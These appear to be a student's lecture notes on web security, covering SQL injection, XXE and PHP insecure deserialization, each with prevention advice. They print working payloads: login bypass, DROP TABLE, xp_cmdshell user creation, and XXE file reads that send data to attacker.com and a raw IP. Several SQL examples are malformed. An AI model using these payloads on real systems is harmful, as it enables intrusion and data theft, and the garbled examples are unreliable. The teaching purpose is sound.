# Lecture: <u>Web Technology and Web Application Security</u>
## Sql Injection
__SQL injection__ usually occurs when you ask a user for input, like their username/userid, and instead of a name/id, the user gives you an SQL statement that you will unknowingly run on your database
</br></br></br> 

![sql injection](sql_injection.jpg)
_Firgure 1.1_
</br></br>
__Explaination:__ From figure 1.1, the hacker can inject the ___malicious string___ from the client as __$user__ that can be drop all data from database, insert new data to database or get all user inforation from the database.

### <u>Example 1</u>
![example](sql_example.jpg)
</br>
From the example, the ___malicious string___ is `'; DROP TABLE USERS;--`. Therefore the final sql is `SELECT passwd FROM USERS WHERE uname IS ''; DROP TABLE USERS;--`, it will get password from users table with condition uname is empty string and drop users table from the database.

### <u>Example 2</u>
__Authenication with Back-End DB__
```PHP
set UserFound = execute("SELECT * FROM UserTable  WHERE 
username ='" & form("user") & "'AND 
password='" & form("pwd") & "'");
if not UserFound.EOF
    Authenication correct
else Fail
```
__Input__
```
' OR 1=1 --
```
__Server execution__
```PHP
set UserFound = execute("SELECT * FROM UserTable  WHERE 
username ='" & "' OR 1=1 --" & "'AND 
password='" & "'" & "'");
if not UserFound.EOF
    Authenication correct
else Fail
```
__SQL execution__

```sql
SELECT * FROM  UserTable  WHERE username = '' OR 1=1 -- AND password = ''
```
+ From the code above hacker can attack at variable user and pwd, that mean hacker can inject ___malicious string___ to the back-end via these two variable but hacker cannot login to the website, if the result from the query is empty.

+ If hacker put `' OR 1=1 --` as a malicious string at user variable, it will return ___true___ and then retrn all record as a result. It mean hacker can enter to the website, because the result is nut empty

### <u>Example 3</u>
Login using wildcard query  

__Initial Query__
```sql
SELECT * FROM user = 'name' AND pwd = 'passwrd'
```
__Input__
```
' OR WHERE pwd LIKE '%'
``` 
For bith username and password  

__SQL execution__
```sql
SELECT * FROM user = '' OR WHERE pwd LIKE '%' AND pwd = '' OR WHERE pwd LIKE '%'
```  

__Summary :__ Hacker can login with the credential of the first person in the database, who is typically administrator, because wildcard can match any password that is in database

### <u>Example 4</u>

Add user account via sql injection  
__Initial Query__
```sql
SELECT * FROM user = 'name' AND pwd = 'passwrd'
```
__Input__
```
'exec xp_cmdshell 'net user badguy badpwd'/ ADD --
```
__SQL execution__
```sql
SELECT * FROM user = ''exec xp_cmdshell 'net user badguy badpwd'/ ADD -- AND pwd = 'passwrd'
```
+ _badguy: it is the badguy username_  
+ _badpwd: it is the badguy password_  

__Summary :__ Now, hacker can create their own password on the host database that mean hacker can modify the host database appropriatly.

### <u>Example 5</u>
Get data from another table  

__Initial Query__
```sql
SELECT * FROM user = 'name' AND pwd = 'passwrd'
```
__Input__
```
' AND 1=0 UNION SELECT * FROM credicards --
```
__SQL execution__
```sql
SELECT * FROM user = '' AND 1=0 UNION SELECT * FROM credicards --AND pwd = 'passwrd'
```

__Summary :__ First, hacker maker result from user table to be empty by using `AND 1=0`, it will always return empty record and then union the empty result with the result that get from creditcards table. It will return all record from the creditcards table. 

---

## Second-Order SQL Injection

___Second-Order SQL Injection___ is a storing hacker's data in the database, that can be later used to conduct SQL injection.

### <u>Example 1</u>

__Code__
```PHP
new_passwd = request.getParameter("new_passwd")
uname = session.getUsername();
sql = "UPDATE USERS SET passwd= '"+ escape(new_passwd) + "' WHERE uname='" + uname + "'";
```
From code above Username not escape, because originally escape before entering DB, now it is inside our trust zone (DB)

__SQL execution__
+ _new_passwd = "cracked"_
+ _uname = "admin"_  
```SQL
UPDATE USERS SET passwd = '12345' WHERE uname = 'admin';
```

__Summary :__ Now, hacker can store their own password that can use later to get data from database or do a SQL Injection.

---
## Blind SQL Injection

 ___Blind SQL injection___ happen when an application is vulnerable to SQL injection, but its HTTP responses do not contain the results of the relevant SQL query or the details of any database errors.

With ___blind SQL injection___ vulnerabilities, many techniques such as UNION attacks are not effective, because they rely on being able to see the results of the injected query within the application's responses. It is still possible to exploit blind SQL injection to access unauthorized data, but different techniques must be used. 

#### Type of blind SQL Injection
+ ___Content-based___ : An attacker may verify whether a sent request returned true or false in a few ways.  
+ ___Time-based___ : This type of blind SQL injection relies on the database pausing for a specified amount of time, then returning the results, demonstrate successful SQL query executing. 

__Example for content-based__
```
    /--Before manipulate--/
    http://www.shop.local/item.php?id=34 

    /--First manipulate--/
    http://www.shop.local/item.php?id=34 and 1=2

    /--Second first manipulate--/
    http://www.shop.local/item.php?id=34 and 1=1
```
__Explaination__ : 
+ __Before manipulate__ : the link is a link that use to retrieve product that has id equals to 34 from the database
+ __First manipulate__ : Attacker manipulate the link that will cause query cannot return any record from database.
+ __Second manipulate__ : Attacker manipulate the link that will cause query can return product with id equal to 34 from database.

If the second manipulate can return result from database, it means this page is vulnerable to SQL injection

__Example for time-based__
```
    /--Before manipulate--/
    http://www.shop.local/item.php?id=34 

    /--First manipulate--/
    http://www.shop.local/item.php?id=34 andif(1=1, sleep(10), false)

```
__Explaination__ : Attackers try to check that this page is vulnerable to SQL Injection by using delay command to delay response from database. If the page delays for 10 second to show the result from database, it means this page is vulnerable to SQL Injection,

---

## How to prevent SQL Injection

+ Validate all input
+ Whitelist permitted characters
+ Escaping Quotes
+ Prepare statements

### <u>+ Validate all input</u>
Filter out any character that has special meaning that can cause SQL Injection, check the data type(e.g., id field must be integer)
### <u> Whitelist permitted characters</u>
1. Blacklisting "bad" characters doesn't work
2. Allow only good set of safe values: using ___regular expression___ to filter the input string.
### <u>+ Escaping Quotes</u>
Special character such as __'__ provide distinction betwen data and code in queries: Different database have different rules for escaping  
__Example__: escape(o'connor) = o\\'connor __OR__  o''connor
### <u>+ Prepare statements</u>
Allow creation of static queries with bind variables; this preserves the structure of the intended query,

__Steps__
1. Prepare an SQL query with empty values as placeholders (with a question  mark for each value).
2. Bind variables to the placeholders by stating each variable, along with its type.
3. Execute query.

__The four variable types allowed:__
+ string: __s__
+ integer: __i__
+ double: __d__
+ blob: __b__

__Example__
```PHP
$stmt = $mysqli->prepare("SELECT * FROM student WHERE name = ? ");
$stmt->bind_param("s", $_POST['name']);
$stmt->execute();
//fetching result would go here, but will be covered later
$stmt->close();
```
__Attacker Input__
```
Robert'); DROP TABLE student; --
```
The input will be treat like a normal string not query.

---

## XML External Entities (XXE)

___XXE___  is a web security vulnerability that can cuase network resource unavailable to its intended users by temporarily or indefinitely disrupting services of a host connected to the Internet ___(DoS Attack or Denial of Service attack)___. Moreover, attacker can access to local or remote files and services, by abusing a widely available, rarely used feature in XML parsers.

![xxe1](xxe1.jpg)

__What is XML?__

__XML__ stands for eXtensible Markup Language, that designed to store and transport data and be both human and machine readable.

___Request___
```PHP
POST http://example.com/xml HTTP/1.1
<foo>
Hello world
</foo>
```
___Request___
```HTTP
HTTP/1.0 200 OK
Hello world
```
___foo tag___ is XML mark up

__XML__ also can create a set of markup declaration that define a document type.

__Example__

___Request___
```PHP
POST http://example.com/xml HTTP/1.1
<!DOCTYPE foo[
    <!ELEMENT foo ANY>
    <!ENTITY bar "World">
]>
<foo>
Hello &bar
</foo>
```
___Response___
```HTTP
HTTP/1.0 200 OK
Hello World
```
When we decalre element ___"bar"___ as World, any time ___&bar___ is used. the XML parser will replace with the word "World", that we create at the first time.

### __Type of XXE Attack__
+ Billion laugh attack
+ Server-side Request Forgery (SSRF) attack

__<u>Billion laugh attack</u>__

This attack is a type of DoS attack that is aimed at parsers of XML document. It can cause a XML parsers work overload, that can make server breakdown.

__Example__

___Request___
```PHP
POST http://example.com/xml HTTP/1.1
<!DOCTYPE foo[
    <!ELEMENT foo ANY>
    <!ENTITY bar "World">
    <!ENTITY t1 "&bar;&bar;">
    <!ENTITY t2 "&t1;&t1;&t1;&t1;">
    <!ENTITY t3 "&t2;&t2;&t2;&t2;&t2;">
]>
<foo>
    Hello &t3
</foo>
```
___Response___
```HTTP
HTTP/1.0 200 OK
Hello World World World World World World World World World World World World World World World World World World World World World World World World World World World World World World World World World World World World World World World World 
```
From the example, XML parser can parse the request to ___Hello and World 40 times___, this might not be an huge impact to server. In contrast, if attacker use a request that contain entity, that can parse for a million or billoin time, it can cause server break down because XML parser work overload.

__<u>Server-side requestr Forgery (SSRF) attack</u>__

___SSFR attack___ use vulnerability of XML that is including the external source feature called Document Type definition (DTD). It can use by keyword "SYSTEM" and follow by the target uri.

```XML
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN"
"http://wwww3.org/TR/xhtml1/DTD/html1-transitional.dtd" [
<!ENTITY chapter.1 SYSTEM "./chapter1.xml">
<!ENTITY chapter.2 SYSTEM "./chapter2.xml">
<!ENTITY chapter.3 SYSTEM "./chapter3.xml">
<! -- And so forth -->
]>
<html>
<!-- Use the entities ti load in the chapters -->
    &chapter.1;
    &chapter.2;
    &chapter.3;
</html>
```

___Attack Request___
```XML
<?xml version="1.0" encoding="UTF-8"?> 
<!DOCTYPE note [
<!ENTITY file SYSTEM "file:////etc/passwd">
]>
<note>
    <Author>Mitchell Moser</Author>
    <Subject>Gimme the Loot</Subject>
    <Content>&file;</Content>
</note>
```
Suppose this XML input containing a reference to an external entity, that can process by a weakly configured XML parse. It will return result as the picture below.

![xml](xml.jpg)

However, it is limited for attacker by the file must not contain XML special character such as ___<, > and &___. In contrast, in PHP application, they can easily break the limitaion by using __"PHP protocol wrappers"__

___Request___
```PHP
POST http://example.com/xml.php HTTP/1.1
<!DOCTYPE foo[
    <!ELEMENT foo ANY>
    <!ENTITY bar SYSTEM
    "php://filter/read=convert.base64-encode/resource=/etc/fstab">
]>
<foo>
    &bar;
</foo>
```
___Response___
![response](xml_response.jpg)

### __<u>Evolved XXE Attacks - Direct Feedback Channel</u>__
Using ___"![CDATA["___ as charater data, we are also able to include som special charaters in the response message.

__Target server__
```XML
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE text[
    <!ENTITY % start "<![CDATA[">
    <!ENTITY % goodies SYSTEM "file:///etc/fstab">
    <!ENTITY % end "]]>">
    <!ENTITY % dtd SYSTEM "http://54.200.84.13/parameter.dtd">
    %dtd;
]>
<text>@all;</text>
```
Target server is __http://54.200.84.13/parameter.dtd__

__Parameter.dtd on attacker's server__
```XML
<?xml version="1.0" encoding="utf-8"?><!ENTITY all '%start;%goodies;%end;'>
```
![picture](direct.jpg)

__<u>Evolved XXE Attacks -Out of Band Channel</u>__

All of the previuos trick is __in band channel__ which an attacker can send request with an XXE payload and get a response from the web application

The __Out of Band Channel__ requires an attacker make additional or modify request to attacker's server to get target's content information 

___Request___
```PHP
POST http://example.com/xml.php HTTP/1.1
<!DOCTYPE data [
    <!ELEMENT % file SYSTEM
    "file:///etc/lsb-release">
    <!ENTITY dtd SYSTEM
    "http://attacker.com/evil.dtd">
    %dtd;
]>
<data>
    &send;
</data>
```
___Attacker's DTD___
```PHP
<!ENTITY % all "<!ENTITY send SYSTEM 'http://attacker.com/?collect=%file;'>">
%all;
```
![oobc picture](oobc.jpg)

## How to prevent XXE
+ use another data formats that is complex less than ___XML___, such as ___JSON___.
+ Patch all ___XML___ processors and libraries in use by the application
+ Disable ___XXE___ and ___DTD___ in all XML parsers
+ Implement positive ___"whitelisting"___ server-side input validation, filtering input, or sanitization.

---

## Vulnerability Deserialization
What are ___Deserialization___ and ___Serialization___ ?

+ ___Serialization___ : It is a process of converting an object into a format string. It can save to local storage or data store, sent through streams, and sent over a network.

+ ___Deserialization___ : It is a process of converting back of format string to create a program object, that can execute or run.

___PHP application___ provides funtion that use to serialization and deserialization. They are `serialize()` and `unserialize()`. 

__<u>Example 1</u>__

___PHP Code___
```PHP
<?php
$the_array = array("Lorem", "Ipsum", "Dolor");
$serialized = serialize($the_array);
print $serialized
?>
```
___Result___ : `a:3:{i:0;s:5:"Lorem";i:1;s:5:"Ipsum";i:2;s:5:"Dolor";}`

___Meaning___
```
a:3{ ====> Array of 3 Values

i:0, i:1, i:2 ====> Integer, value[index-0, index-1, index-2]

s:5:"Lorem" ====> String, 5 chars long, string value "Lorem"

s:5:"Ipsum" ====> String, 5 chars long, string value "Ipsum"

s:5:"Dolor" ====> String, 5 chars long, string value "Dolor"
``` 
__<u>Example 2</u>__

___PHP Code___
```PHP
<?php
// Simple class definition
class User
{
    // class data
    public $age = 0;
    public $name = '';
    // Print data
    public function PrintData ()
    {
        echo 'User ' . $this->name.' is ' . $this->age .' years old. <br />';
    }
}
// create a user
$usr = new User ();
// Set user data
$usr->age = 20;
$usr->name = 'John';
// Print data
$usr->PrintData () ;
// Serialize object and print output
echo serialize ($usr) ;
?>
```

___Result___ : 
```
<--Original text-->
User John is 20 years old.

<--Serialized text-->
O:4:"User":2:{s:3:"age";i:20;s:4:"name";s:4:"John";}
```

___Meaning___
```
0:4: ===> Number of charactor in object's name 

"User":2: ===> Object named "User" has two elements 

s:3:"age" ===> String 3 characters long value "age"

:20 ===> "age" contains Integer value 20

s:4:"name" ===> Sting 4 characters long value "name"

s:4:"John" ===> "name" contains String value "John"
``` 

__Unsecure deserialization__

Serialization will be not secure if we use unserialize() on __user supplied data__ and in get request

## How to prevent unsecure deserialization

+ Not use in get request
+ Not use deserialize with data supplied.

## Exercises
__Code__
```PHP
<?php
class foo {
    public $file = "test.txt";
    public $data = "text";
    function __destruct(){
        file_put_contents($this->file, $this->data);
    }
}
$file_name = $_GET['session_filename'];

print "Readfile " . $file_name ."<br>";
if(!file_exists($file_name))
{
    print "no file\n";
}
else
{
    unserialize(file_get_contents($file_name));
}
?>
```
__Result (Not sure)__
```
O:3:"foo":2:{s:4:"file";s:12:"filename.txt";s:4:"data";s:4:"text";}
```